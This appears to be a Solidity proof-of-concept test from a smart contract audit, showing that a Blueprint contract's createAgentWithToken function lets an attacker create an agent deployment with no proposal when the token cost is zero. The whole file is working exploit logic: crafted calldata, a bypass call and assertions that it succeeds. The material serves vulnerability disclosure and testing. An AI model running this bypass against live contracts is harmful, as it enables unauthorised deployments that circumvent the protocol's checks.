// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // Admin sets up a zero-cost payment token (normal configuration)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 freshProjectId = keccak256("fresh-project-l02");
        string memory base64Proposal = "dummy-proposal";
        string memory serverURL = "http://example.com";
        address privateWorker = attacker;
        address tokenAddress = address(mockToken);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            freshProjectId,
            base64Proposal,
            privateWorker,
            serverURL,
            tokenAddress
        );

        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed: deployment without proposal should succeed");

        (address solver, bytes32 proposalId, bytes32[] memory deploymentIds) =
            blueprint.getProjectInfo(freshProjectId);
        assertEq(proposalId, bytes32(0), "proposal should be zero");
        assertEq(deploymentIds.length, 1, "deployment request should exist");
        // solver is dummyAddress because createAgentWithToken passes dummyAddress as solver
        assertEq(solver, address(0), "solver should be dummy");
    }
}
